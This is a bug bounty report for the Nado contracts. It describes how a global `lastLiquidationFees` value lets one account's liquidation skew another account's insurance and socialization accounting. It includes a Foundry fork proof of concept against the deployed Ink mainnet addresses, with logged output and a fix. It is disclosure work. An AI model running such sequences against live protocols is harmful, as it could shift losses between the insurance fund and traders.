# Nado — Global `lastLiquidationFees` lets another account's liquidation change how a subaccount's finalization uses the insurance fund

| Field | Value |
|---|---|
| Program | Nado (HackenProof) |
| Asset | `https://github.com/nadohq/nado-contracts` (Smart Contract) |
| Category | Business Logic (attacks on logic / insurance accounting) |
| Suggested severity | Low |
| Component | `ClearinghouseLiq.sol` (`_finalizeSubaccount`, `_handleLiquidationPayment`) |
| Network | Ink mainnet, chain id 57073, fork block 64217668 |

## Summary

`ClearinghouseLiq` keeps one global `lastLiquidationFees` value. Every liquidation overwrites it (last writer wins). Account finalization uses this global value in two places:

```solidity
v.insurance = insurance;
v.insurance -= lastLiquidationFees;
v.canLiquidateMore = (quoteBalance.amount + v.insurance) > 0;
...
v.insurance = perpEngine.socializeSubaccount(txn.liquidatee, v.insurance);
...
v.insurance += lastLiquidationFees;
insurance = v.insurance;
```

The value is meant to exclude the fee credited by the immediately preceding liquidation of the same account. If another account B is liquidated between account A's liquidation and A's finalization, `lastLiquidationFees` holds B's fee. A's finalization then:

- covers A's deficit with insurance minus **B's** fee, not minus A's fee, and
- restores **B's** fee to the insurance fund at the end, not A's fee.

The effect is a shift between the insurance fund and the open-interest holders who absorb A's socialized loss. The PoC below shows it on the real Ink deployment with real product settings.

## Description

When an underwater perp position is liquidated, `_handleLiquidationPayment` transfers a liquidation fee from the liquidator to the insurance fund (`insurance += v.liquidationFees`) and stores the fee in the global `lastLiquidationFees = v.liquidationFees`.

When an account is finalized, `_finalizeSubaccount` first settles the account's negative `vQuoteBalance` against its quote balance. The remaining deficit is covered by the insurance fund through `PerpEngine.socializeSubaccount`, and any part that insurance cannot cover is socialized onto the product open interest through `cumulativeFundingLongX18` / `cumulativeFundingShortX18`.

To avoid counting the fee just credited by the account's own liquidation as usable insurance, finalization subtracts `lastLiquidationFees` before computing usable insurance (`v.insurance = insurance - lastLiquidationFees`), and adds it back after socialization (`v.insurance += lastLiquidationFees`). Because the variable is global, a liquidation of a different account overwrites it. Finalizing A after that uses B's fee in both formulas. The amount of A's deficit that insurance covers changes by `feeA - feeB`, and the insurance fund after the finalization keeps `feeB` instead of `feeA`.

## Root cause

`lastLiquidationFees` is a single `int128` in `ClearinghouseStorage` (`contracts/ClearinghouseStorage.sol:25`), not keyed by subaccount. It is set in `_handleLiquidationPayment` (`contracts/ClearinghouseLiq.sol:602`) and read in `_finalizeSubaccount` (`contracts/ClearinghouseLiq.sol:374` and `415`):

```solidity
// contracts/ClearinghouseLiq.sol:368-375
v.insurance = insurance;
v.insurance -= lastLiquidationFees;
v.canLiquidateMore = (quoteBalance.amount + v.insurance) > 0;
...
// contracts/ClearinghouseLiq.sol:391-394
v.insurance = perpEngine.socializeSubaccount(
    txn.liquidatee,
    v.insurance
);
...
// contracts/ClearinghouseLiq.sol:415-416
v.insurance += lastLiquidationFees;
insurance = v.insurance;
```

`_finalizeSubaccount` never checks that `lastLiquidationFees` belongs to the liquidatee being finalized.

## Impact (logic / accounting)

This is a wrong-payer accounting bug in the liquidation loss distribution:

1. Insurance coverage for A's deficit changes by `feeA - feeB`. With a larger unrelated fee B, insurance covers less of A's debt.
2. The loss socialized to open-interest holders changes by `feeA - feeB`. With a larger B fee, open-interest holders pay less and the insurance fund keeps the difference (`feeB` is restored instead of `feeA`).
3. `canLiquidateMore` for A is computed with insurance minus B's fee. A different account's liquidation therefore changes whether `canLiquidateMore` is true or false for A. When it is false, `_finalizeSubaccount` skips the check that requires A's other spot balances to be zero before socializing.

The amount at stake per event is at most the size of one liquidation fee. No funds are stolen and no direct loss of user principal is shown. The accounting result depends on an event that belongs to a different subaccount, which is incorrect behavior of the liquidation logic.

## Steps to reproduce (real Ink settings)

**Environment**

- Chain id 57073, fork block 64217668. RPC: `https://rpc-gel.inkonchain.com` (or `INK_RPC_URL`).
- Foundry `forge` 1.10.1, `solc` 0.8.13.
- Run:

```sh
export PATH="$HOME/.foundry/bin:$PATH"
cd targets/nado
forge test --match-path 'test/ForkPocLead1.t.sol' -vv
```

**Real deployed contracts used**

| Contract | Address |
|---|---|
| Endpoint | `0x05ec92D78ED421f3D3Ada77FFdE167106565974E` |
| Clearinghouse | `0xD218103918C19D0A10cf35300E4CfAfbD444c5fE` |
| PerpEngine | `0xF8599D58d1137fC56EcDd9C16ee139C8BDf96da1` |
| SpotEngine | `0xFcD94770B95fd9Cc67143132BB172EB17A0907fE` |
| OffchainExchange | `0x8373C3Aa04153aBc0cfD28901c3c971a946994ab` |
| Verifier | `0x9aCdC66459A323Fbb6eB77C5AA96a30234feCf17` |
| Sequencer | `0xA875966f05d2b4149CD889aAB7D93Fe8252C633A` |
| Quote token (USD₮0, 6 decimals) | `0x0200C29006150606B650577BBE7B6248F58470c1` |

**Real product settings (perp product 66)**

- Listed perp market, `openInterest == 0` at fork block 64217668.
- `sizeIncrement`: `1e18` x18, `minSize`: `1e20` x18.
- `priceX18`: `543024999999999998` (0.543025), `longWeightInitialX18`: `8e17` (0.8), `longWeightMaintenanceX18`: `0.9`.
- At the fork block the insurance fund is `1408078608969617141646840` (about $1.408M).

**Accounts**

Four generated test keys: Alice and Bob (two long traders), Carol (short maker for both), and a liquidator. Subaccount id is `bytes32(abi.encodePacked(user, bytes12(uint96(1))))`. Quote is set on the fork with forge-std `deal` (test funds only), then deposited through the real path: `depositCollateralWithReferral` → wait `SLOW_MODE_TX_DELAY` → `executeSlowModeTransaction`. Orders and `LiquidateSubaccount` are signed with real EIP-712 signatures (domain chain id 57073, verifying contract = Endpoint). Sequencer transactions are sent from the real sequencer address. Only the batch Schnorr signature check on the Verifier proxy (`requireValidSignature(bytes32,bytes32,bytes32,uint8)`) is stubbed with `vm.mockCall`, because the PoC does not hold the sequencer Schnorr key.

**Sequence**

1. Fund and deposit: Alice 2.3M, Bob 4.5M, Carol 10M, liquidator 10M (USD₮0).
2. Match 1: Alice (taker) buys 20,000,000 units long at 0.543025 against Carol (maker, short). Match 2: Bob (taker) buys 40,000,000 units long at 0.543025 against Carol (maker, short). `openInterest` = `2 * (20M + 40M) = 120M` units. All accounts keep positive initial health.
3. A sequencer `UpdatePrice` sets price to 0.2715125 (-50%). Alice and Bob are under maintenance.
4. The liquidator liquidates Alice's full long position (20M units, product 66). This sets `lastLiquidationFees = feeAlice` and adds `feeAlice = 54302500000000000000000` to insurance. Alice `amount == 0`, `vQuoteBalance < 0`.
5. Snapshot the fork state. **Run 1:** the liquidator finalizes Alice (`productId = type(uint32).max`, `amount = 0`). Record insurance and `cumulativeFundingLongX18` for product 66.
6. Restore the snapshot. **Run 2:** the liquidator liquidates Bob's full long position (40M units). This overwrites `lastLiquidationFees` with `feeBob = 108605000000000000000000` (2 × `feeAlice`). Then the liquidator finalizes Alice. Record the same values.

## Proof of concept

Files: `targets/nado/test/ForkPocBase.t.sol`, `targets/nado/test/ForkPocLead1.t.sol`.

### `test/ForkPocBase.t.sol`

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

import "contracts/common/Constants.sol";
import "contracts/Endpoint.sol";
import "contracts/interfaces/IEndpoint.sol";
import "contracts/interfaces/IOffchainExchange.sol";
import "contracts/interfaces/clearinghouse/IClearinghouse.sol";
import "contracts/interfaces/engine/IProductEngine.sol";
import "contracts/interfaces/engine/IPerpEngine.sol";
import "contracts/interfaces/engine/ISpotEngine.sol";
import "contracts/libraries/RiskHelper.sol";

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

/// @notice Base for standalone PoCs that fork Ink mainnet (chain id 57073).
/// It uses the real deployed Nado addresses, roles and product settings.
///
/// Fork RPC selection:
/// - `INK_RPC_URL` if set (recommended);
/// - else `ETH_RPC_URL` if it points to Ink (chain id 57073);
/// - else the public Ink RPC `https://rpc-gel.inkonchain.com` (pinned block).
///
/// Sequencer batches are submitted as the real sequencer EOA. The on-chain
/// Schnorr check on the batch digest is bypassed with vm.mockCall on the real
/// Verifier proxy, because the PoC does not hold the sequencer's Schnorr key.
/// User transactions and orders are signed for real with generated test keys.
abstract contract ForkPocBase is Test {
    // --- real Ink mainnet deployment (chain id 57073) -------------------
    address internal constant ENDPOINT =
        0x05ec92D78ED421f3D3Ada77FFdE167106565974E;
    address internal constant CLEARINGHOUSE =
        0xD218103918C19D0A10cf35300E4CfAfbD444c5fE;
    address internal constant SPOT_ENGINE =
        0xFcD94770B95fd9Cc67143132BB172EB17A0907fE;
    address internal constant PERP_ENGINE =
        0xF8599D58d1137fC56EcDd9C16ee139C8BDf96da1;
    address internal constant OFFCHAIN_EXCHANGE =
        0x8373C3Aa04153aBc0cfD28901c3c971a946994ab;
    address internal constant VERIFIER =
        0x9aCdC66459A323Fbb6eB77C5AA96a30234feCf17;
    address internal constant QUOTE_TOKEN =
        0x0200C29006150606B650577BBE7B6248F58470c1; // USD₮0, 6 decimals
    address internal constant SEQUENCER =
        0xA875966f05d2b4149CD889aAB7D93Fe8252C633A;

    uint256 internal constant FORK_BLOCK = 64217668;

    // --- test keys (not real users) ------------------------------------
    uint256 internal alicePk = uint256(keccak256("nado.fork.alice"));
    uint256 internal bobPk = uint256(keccak256("nado.fork.bob"));
    uint256 internal liqPk = uint256(keccak256("nado.fork.liquidator"));

    address internal alice;
    address internal bob;
    address internal liq;

    function _forkInk() internal {
        alice = vm.addr(alicePk);
        bob = vm.addr(bobPk);
        liq = vm.addr(liqPk);

        string memory rpc = vm.envOr("INK_RPC_URL", string(""));
        if (bytes(rpc).length == 0) {
            string memory eth = vm.envOr("ETH_RPC_URL", string(""));
            if (bytes(eth).length > 0) {
                vm.createSelectFork(eth);
                if (block.chainid == 57073) {
                    emit log_named_uint(
                        "fork: ETH_RPC_URL is Ink, block",
                        block.number
                    );
                    return;
                }
                emit log_named_uint(
                    "fork: ETH_RPC_URL chain id is not Ink, falling back to public Ink RPC",
                    block.chainid
                );
            }
            rpc = "https://rpc-gel.inkonchain.com";
        }
        vm.createSelectFork(rpc, FORK_BLOCK);
        require(block.chainid == 57073, "fork is not Ink mainnet (57073)");
        emit log_named_uint("fork: Ink block", block.number);
    }

    // --- contracts ------------------------------------------------------
    function _ep() internal pure returns (Endpoint) {
        return Endpoint(ENDPOINT);
    }

    function _oe() internal pure returns (IOffchainExchange) {
        return IOffchainExchange(OFFCHAIN_EXCHANGE);
    }

    function _ch() internal pure returns (IClearinghouse) {
        return IClearinghouse(CLEARINGHOUSE);
    }

    function _perp() internal pure returns (IPerpEngine) {
        return IPerpEngine(PERP_ENGINE);
    }

    function _spot() internal pure returns (ISpotEngine) {
        return ISpotEngine(SPOT_ENGINE);
    }

    // --- subaccounts / funding -----------------------------------------

    function _sub(address user) internal pure returns (bytes32) {
        return bytes32(abi.encodePacked(user, bytes12(uint96(1))));
    }

    /// @dev Give a test address quote tokens on the fork. These are test
    /// funds, not real deposits.
    function _fundQuote(address user, uint256 amount6) internal {
        deal(QUOTE_TOKEN, user, amount6);
        require(
            IERC20Like(QUOTE_TOKEN).balanceOf(user) == amount6,
            "deal failed"
        );
    }

    /// @dev Real deposit path: depositCollateralWithReferral -> 3 day slow
    /// mode delay -> executeSlowModeTransaction.
    function _deposit(address user, uint256 amount6) internal {
        vm.startPrank(user);
        IERC20Like(QUOTE_TOKEN).approve(ENDPOINT, type(uint256).max);
        _ep().depositCollateralWithReferral(
            _sub(user),
            QUOTE_PRODUCT_ID,
            uint128(amount6),
            "-1"
        );
        vm.stopPrank();
        vm.warp(block.timestamp + SLOW_MODE_TX_DELAY + 1);
        _ep().executeSlowModeTransaction();
    }

    // --- sequencer batch submission -------------------------------------

    function _submitAsSequencer(bytes memory transaction) internal {
        bytes[] memory txs = new bytes[](1);
        txs[0] = transaction;
        uint64 idx = _ep().nSubmissions();
        vm.mockCall(
            VERIFIER,
            abi.encodeWithSignature(
                "requireValidSignature(bytes32,bytes32,bytes32,uint8)"
            ),
            ""
        );
        vm.prank(SEQUENCER);
        _ep().submitTransactionsChecked(idx, txs, bytes32(0), bytes32(0), 1);
    }

    function _submitAsSequencerExpectRevert(
        bytes memory transaction,
        bytes memory expectedRevertData
    ) internal {
        bytes[] memory txs = new bytes[](1);
        txs[0] = transaction;
        uint64 idx = _ep().nSubmissions();
        vm.mockCall(
            VERIFIER,
            abi.encodeWithSignature(
                "requireValidSignature(bytes32,bytes32,bytes32,uint8)"
            ),
            ""
        );
        vm.prank(SEQUENCER);
        vm.expectRevert(expectedRevertData);
        _ep().submitTransactionsChecked(idx, txs, bytes32(0), bytes32(0), 1);
    }

    // --- EIP-712 / signatures -------------------------------------------

    function _domainSeparator() internal view returns (bytes32) {
        return
            keccak256(
                abi.encode(
                    keccak256(
                        "EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"
                    ),
                    keccak256("Nado"),
                    keccak256("0.0.1"),
                    block.chainid,
                    ENDPOINT
                )
            );
    }

    function _eip712Hash(bytes32 structHash)
        internal
        view
        returns (bytes32)
    {
        return
            keccak256(abi.encodePacked("\x19\x01", _domainSeparator(), structHash));
    }

    function _userDigest(IEndpoint.TransactionType t, bytes memory body)
        internal
        view
        returns (bytes32)
    {
        return _eip712Hash(IVerifierLike(VERIFIER).computeDigest(t, body));
    }

    function _userSig(
        IEndpoint.TransactionType t,
        bytes memory body,
        uint256 pk
    ) internal view returns (bytes memory) {
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, _userDigest(t, body));
        return abi.encodePacked(r, s, v);
    }

    function _signedOrderFor(
        uint32 productId,
        bytes32 sender,
        int128 priceX18,
        int128 amount,
        uint64 expiration,
        uint64 nonce,
        uint128 appendix,
        uint256 pk
    ) internal view returns (IEndpoint.SignedOrder memory so) {
        so.order = IEndpoint.Order({
            sender: sender,
            priceX18: priceX18,
            amount: amount,
            expiration: expiration,
            nonce: nonce,
            appendix: appendix
        });
        bytes32 digest = _oe().getDigest(productId, so.order);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        so.signature = abi.encodePacked(r, s, v);
    }

    // --- transaction builders -------------------------------------------

    function _txUpdatePrice(uint32 productId, int128 price)
        internal
        pure
        returns (bytes memory)
    {
        return
            abi.encodePacked(
                uint8(IEndpoint.TransactionType.UpdatePrice),
                abi.encode(IEndpoint.UpdatePrice(productId, price))
            );
    }

    function _txMatchOrders(
        uint32 productId,
        IEndpoint.SignedOrder memory taker,
        IEndpoint.SignedOrder memory maker
    ) internal pure returns (bytes memory) {
        return
            abi.encodePacked(
                uint8(IEndpoint.TransactionType.MatchOrders),
                abi.encode(IEndpoint.MatchOrders(productId, taker, maker))
            );
    }

    function _txLiquidate(
        bytes32 sender,
        bytes32 liquidatee,
        uint32 productId,
        bool isEncodedSpread,
        int128 amount,
        uint64 nonce,
        uint256 pk
    ) internal view returns (bytes memory) {
        IEndpoint.LiquidateSubaccount memory t = IEndpoint.LiquidateSubaccount(
            sender,
            liquidatee,
            productId,
            isEncodedSpread,
            amount,
            nonce
        );
        bytes memory body0 = abi.encode(
            IEndpoint.SignedLiquidateSubaccount(t, bytes(""))
        );
        bytes memory sig = _userSig(
            IEndpoint.TransactionType.LiquidateSubaccount,
            body0,
            pk
        );
        return
            abi.encodePacked(
                uint8(IEndpoint.TransactionType.LiquidateSubaccount),
                abi.encode(IEndpoint.SignedLiquidateSubaccount(t, sig))
            );
    }

    function _nonce(address user) internal view returns (uint64) {
        return _ep().getNonce(user);
    }

    function _expiry() internal view returns (uint64) {
        return uint64(_ep().getTime() + 1000);
    }
}

interface IVerifierLike {
    function computeDigest(
        IEndpoint.TransactionType txType,
        bytes calldata transactionBody
    ) external view returns (bytes32);
}
```

### `test/ForkPocLead1.t.sol`

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "./ForkPocBase.t.sol";
import "contracts/libraries/MathSD21x18.sol";

/// @notice Standalone fork PoC for lead 1 on Ink mainnet.
///
/// Lead 1: ClearinghouseLiq.lastLiquidationFees is a single global value
/// (last writer wins). Finalization of an account subtracts it from the
/// insurance fund before covering the deficit:
///     v.insurance = insurance - lastLiquidationFees;
///     v.canLiquidateMore = (quoteBalance.amount + v.insurance) > 0;
/// and adds it back at the end:
///     v.insurance += lastLiquidationFees;
///
/// If another account B is liquidated between account A's liquidation and
/// A's finalization, lastLiquidationFees is overwritten with B's fee. A's
/// finalization then excludes B's fee instead of A's own fee. The test runs
/// the same fork state twice with snapshot/revert:
///   run 1: liquidate A, finalize A
///   run 2: liquidate A, liquidate B, finalize A
/// and shows that run 2 restores B's fee to the insurance fund instead of
/// A's fee, and socializes a different amount of A's deficit onto open
/// interest.
///
/// Real Ink settings used: perp product 66 at block 64217668,
/// sizeIncrement 1e18, price 0.543025 (halved to 0.2715125).
contract ForkPocLead1Test is ForkPocBase {
    using MathSD21x18 for int128;

    uint32 internal constant PERP_ID = 66;
    int128 internal constant ALICE_SIZE = 20_000_000e18;
    int128 internal constant BOB_SIZE = 40_000_000e18;

    uint256 internal carolPk = uint256(keccak256("nado.fork.carol"));
    address internal carol;

    struct Vars {
        int128 p0;
        int128 p1;
        int128 feeAlice;
        int128 feeBob;
        int128 insuranceRun2;
        int128 cumLongRun2;
        uint256 snap;
    }

    function setUp() public {
        _forkInk();
        carol = vm.addr(carolPk);
    }

    function _cumLong() internal view returns (int128 cumLong) {
        (IPerpEngine.State memory st, ) = _perp().getStateAndBalance(
            PERP_ID,
            _sub(alice)
        );
        cumLong = st.cumulativeFundingLongX18;
    }

    function _openLosingPosition(
        bytes32 takerSub,
        bytes32 makerSub,
        int128 amount,
        uint64 makerNonce,
        uint256 takerPk,
        uint256 makerPk
    ) internal {
        uint64 exp = _expiry();
        _submitAsSequencer(
            _txMatchOrders(
                PERP_ID,
                _signedOrderFor(PERP_ID, takerSub, _v.p0, amount, exp, 0, 1, takerPk),
                _signedOrderFor(PERP_ID, makerSub, _v.p0, -amount, exp, makerNonce, 1, makerPk)
            )
        );
    }

    Vars internal _v;

    function test_lead1_globalLastLiquidationFeesChangesFinalization() public {
        bytes32 a = _sub(alice);
        bytes32 b = _sub(bob);
        bytes32 c = _sub(carol);
        bytes32 l = _sub(liq);

        {
            RiskHelper.Risk memory risk = _perp().getRisk(PERP_ID);
            _v.p0 = risk.priceX18;
            _v.p1 = _v.p0 / 2;
            require(_v.p0 > 0, "no price");
            require(
                risk.longWeightInitialX18 == 8e17,
                "unexpected risk config"
            );
        }

        emit log_named_int("perp productId", int32(PERP_ID));
        emit log_named_int("priceX18 start", _v.p0);
        emit log_named_int("priceX18 after drop", _v.p1);
        emit log_named_int("insurance at fork block", _ch().getInsurance());

        // Alice 2.3M, Bob 4.5M (40M units at ~20% initial margin), Carol 10M
        // (short maker for both), liquidator 10M.
        _fundQuote(alice, 2_300_000e6);
        _fundQuote(bob, 4_500_000e6);
        _fundQuote(carol, 10_000_000e6);
        _fundQuote(liq, 10_000_000e6);
        _deposit(alice, 2_300_000e6);
        _deposit(bob, 4_500_000e6);
        _deposit(carol, 10_000_000e6);
        _deposit(liq, 10_000_000e6);

        // 1) Open two losing long positions for Alice and Bob against Carol.
        _openLosingPosition(a, c, ALICE_SIZE, 0, alicePk, carolPk);
        _openLosingPosition(b, c, BOB_SIZE, 1, bobPk, carolPk);

        {
            (IPerpEngine.State memory st, ) = _perp().getStateAndBalance(
                PERP_ID,
                a
            );
            emit log_named_int("openInterest after open", st.openInterest);
            assertEq(
                st.openInterest,
                2 * (ALICE_SIZE + BOB_SIZE),
                "openInterest after open"
            );
            assertGe(
                _ch().getHealth(a, IProductEngine.HealthType.INITIAL),
                0,
                "alice healthy after open"
            );
            assertGe(
                _ch().getHealth(b, IProductEngine.HealthType.INITIAL),
                0,
                "bob healthy after open"
            );
            assertGe(
                _ch().getHealth(c, IProductEngine.HealthType.INITIAL),
                0,
                "carol healthy after open"
            );
        }

        // 2) Price drops 50%: Alice and Bob are under maintenance.
        _submitAsSequencer(_txUpdatePrice(PERP_ID, _v.p1));
        assertLt(
            _ch().getHealth(a, IProductEngine.HealthType.MAINTENANCE),
            0,
            "alice under maintenance"
        );
        assertLt(
            _ch().getHealth(b, IProductEngine.HealthType.MAINTENANCE),
            0,
            "bob under maintenance"
        );

        // 3) Liquidate Alice's full long position. This sets
        // lastLiquidationFees = feeAlice and credits feeAlice to insurance.
        {
            int128 insuranceBefore = _ch().getInsurance();
            _submitAsSequencer(
                _txLiquidate(
                    l,
                    a,
                    PERP_ID,
                    false,
                    ALICE_SIZE,
                    _nonce(liq),
                    liqPk
                )
            );
            _v.feeAlice = _ch().getInsurance() - insuranceBefore;
        }
        emit log_named_int("feeAlice", _v.feeAlice);
        emit log_named_int("insurance after alice liq", _ch().getInsurance());
        assertGt(_v.feeAlice, 0, "alice liquidation fee must be positive");
        assertEq(
            _perp().getBalance(PERP_ID, a).amount,
            0,
            "alice perp position closed"
        );
        assertLt(
            _perp().getBalance(PERP_ID, a).vQuoteBalance,
            0,
            "alice has negative vQuote"
        );

        // Both runs start from this exact state.
        _v.snap = vm.snapshotState();

        // --- Run 1: finalize Alice right after her liquidation ----------
        _submitAsSequencer(
            _txLiquidate(l, a, type(uint32).max, false, 0, _nonce(liq), liqPk)
        );
        // Keep run 1 results as locals: vm.revertToState also restores the
        // test contract storage, so struct fields written after the snapshot
        // would be reset.
        int128 insuranceRun1 = _ch().getInsurance();
        int128 cumLongRun1 = _cumLong();
        emit log_named_int("run1 insurance after finalize A", insuranceRun1);
        emit log_named_int("run1 cumulativeFundingLong", cumLongRun1);

        assertEq(
            _perp().getBalance(PERP_ID, a).vQuoteBalance,
            0,
            "run1: alice vQuote cleared"
        );
        // All usable insurance was consumed by Alice's deficit, so only
        // Alice's excluded fee is restored to the fund.
        assertEq(
            insuranceRun1,
            _v.feeAlice,
            "run1 insurance after finalize equals alice fee"
        );

        // --- Run 2: liquidate Bob, then finalize Alice ------------------
        require(vm.revertToState(_v.snap), "revert to snapshot failed");

        // 4) Liquidate Bob's full long position. This overwrites the global
        // lastLiquidationFees with feeBob (feeBob = 2 * feeAlice here).
        {
            int128 insuranceBefore = _ch().getInsurance();
            _submitAsSequencer(
                _txLiquidate(
                    l,
                    b,
                    PERP_ID,
                    false,
                    BOB_SIZE,
                    _nonce(liq),
                    liqPk
                )
            );
            _v.feeBob = _ch().getInsurance() - insuranceBefore;
        }
        emit log_named_int("feeBob", _v.feeBob);
        assertGt(_v.feeBob, _v.feeAlice, "bob fee is larger than alice fee");

        _submitAsSequencer(
            _txLiquidate(l, a, type(uint32).max, false, 0, _nonce(liq), liqPk)
        );
        _v.insuranceRun2 = _ch().getInsurance();
        _v.cumLongRun2 = _cumLong();
        emit log_named_int("run2 insurance after finalize A", _v.insuranceRun2);
        emit log_named_int("run2 cumulativeFundingLong", _v.cumLongRun2);

        assertEq(
            _perp().getBalance(PERP_ID, a).vQuoteBalance,
            0,
            "run2: alice vQuote cleared"
        );

        // Run 2 restores Bob's fee (the last writer) to the insurance fund
        // instead of Alice's fee. This is wrong: Bob's liquidation is
        // unrelated to Alice's finalization.
        assertEq(
            _v.insuranceRun2,
            _v.feeBob,
            "run2 insurance after finalize equals bob fee, not alice fee"
        );

        // The extra insurance kept in run 2 is taken from the socialization
        // of Alice's deficit onto open interest. The cumulative long funding
        // differs by feeAlice / openInterest.
        {
            (IPerpEngine.State memory st, ) = _perp().getStateAndBalance(
                PERP_ID,
                a
            );
            int128 socializedDiff = cumLongRun1 - _v.cumLongRun2;
            int128 expectedDiff = _v.feeAlice.div(st.openInterest);
            emit log_named_int("socialized funding diff", socializedDiff);
            emit log_named_int("expected feeAlice / openInterest", expectedDiff);
            assertGt(socializedDiff, 0, "run1 socializes more than run2");
            assertApproxEqAbs(
                socializedDiff,
                expectedDiff,
                2,
                "socialization shifted by alice fee"
            );
        }
    }
}
```

## Observed output

Command: `forge test --match-path 'test/ForkPocLead1.t.sol' -vv`

```
Ran 1 test for test/ForkPocLead1.t.sol:ForkPocLead1Test
[PASS] test_lead1_globalLastLiquidationFeesChangesFinalization() (gas: 13171871)
Logs:
  fork: ETH_RPC_URL chain id is not Ink, falling back to public Ink RPC: 1
  fork: Ink block: 64217668
  perp productId: 66
  priceX18 start: 543024999999999998
  priceX18 after drop: 271512499999999999
  insurance at fork block: 1408078608969617141646840
  openInterest after open: 120000000000000000000000000
  feeAlice: 54302500000000000000000
  insurance after alice liq: 1462381108969617141646840
  run1 insurance after finalize A: 54302500000000000000000
  run1 cumulativeFundingLong: 15288157474228665
  feeBob: 108605000000000000000000
  run2 insurance after finalize A: 108605000000000000000000
  run2 cumulativeFundingLong: 14835636640895331
  socialized funding diff: 452520833333334
  expected feeAlice / openInterest: 452520833333333
Suite result: ok. 1 passed; 0 failed; 0 skipped
```

How to read the numbers (x18 units, 1e18 = $1):

- `feeAlice` = $54,302.5. `feeBob` = $108,605 (2 × `feeAlice`, because Bob's position is twice as large at the same price).
- Run 1: finalize Alice right after her liquidation. All usable insurance is consumed by Alice's deficit, and the excluded fee `feeAlice` is restored. Insurance after = `feeAlice`.
- Run 2: Bob's liquidation sets `lastLiquidationFees = feeBob`. Finalize Alice then excludes `feeBob` instead of `feeAlice` (usable insurance = `insurance - feeBob` = `1462381108969617141646840`, which is `insurance at fork block + feeAlice`), keeps `feeAlice` in the insurance fund instead of spending it on Alice's deficit, and restores `feeBob` at the end. Insurance after = `feeBob`.
- The difference in `cumulativeFundingLongX18` between run 1 and run 2 is `452520833333334` = `feeAlice / openInterest` (`54302500000000000000000 / 120000000000000000000000000`, within 1 wei of x18 rounding). This is the shift of Alice's socialized loss onto open interest.

## Honest limits

- The amount at stake per event is at most one liquidation fee. In the PoC, the shift is `feeAlice` = $54,302.5 out of an insurance fund of about $1.408M. The insurance fund and open-interest holders are both protocol/internal accounts; no user principal is stolen.
- It needs account B to be liquidated between account A's liquidation and A's finalization, with a fee different from A's fee. Fees are 1% of the position notional (50% of the 2% maintenance penalty, `getLiqPriceX18`), so the direction and size of the shift depend on B's position size and price at liquidation.
- The code comments at `contracts/ClearinghouseLiq.sol:592-601` already describe `lastLiquidationFees` as global (last writer wins) and say a different account's liquidation between another account's last liquidation and its finalization can overwrite it. The project treats this as an accepted trade-off in a guard that stops repeated liquidation rounds. This report quantifies the accounting effect; a judge may rate it Low or informational.
- The -50% price move, the position sizes and the deposits are PoC inputs, not live market facts. Quote funds for the test accounts are set with forge-std `deal` and then deposited through the real slow-mode path.
- The sequence uses normal sequencer transactions (order matching, price update, liquidations). Only the batch Schnorr signature check is mocked. User and order signatures are real.
- The bug is in the in-scope repo source (`ClearinghouseLiq.sol`). The deployed Ink Endpoint storage layout differs from the repo copy, so byte-for-byte equality with the audited commit was not proven. The behavior was reproduced on the deployed Ink fork (this PoC).
- For completeness: when the shift makes `canLiquidateMore` false, `_finalizeSubaccount` skips the `balance.amount == 0` check for the liquidatee's other spot balances and proceeds to `spotEngine.socializeSubaccount`. This PoC does not exercise that branch; it demonstrates only the insurance/socialization accounting shift.

## Recommended fix

Key `lastLiquidationFees` by subaccount, so finalization excludes only the fee from the liquidatee's own last liquidation:

```solidity
// ClearinghouseStorage.sol
mapping(bytes32 => int128) internal lastLiquidationFees;

// ClearinghouseLiq.sol, _handleLiquidationPayment
lastLiquidationFees[txn.liquidatee] = v.liquidationFees;

// ClearinghouseLiq.sol, _finalizeSubaccount
int128 excludedFee = lastLiquidationFees[txn.liquidatee];
v.insurance = insurance - excludedFee;
...
v.insurance += excludedFee;
insurance = v.insurance;
// optional: clear the entry after finalization
lastLiquidationFees[txn.liquidatee] = 0;
```

Add a test where account B is liquidated between A's liquidation and A's finalization, and assert that A's finalization uses `insurance - feeA`, restores `feeA`, and that `cumulativeFundingLongX18` does not depend on B's fee.
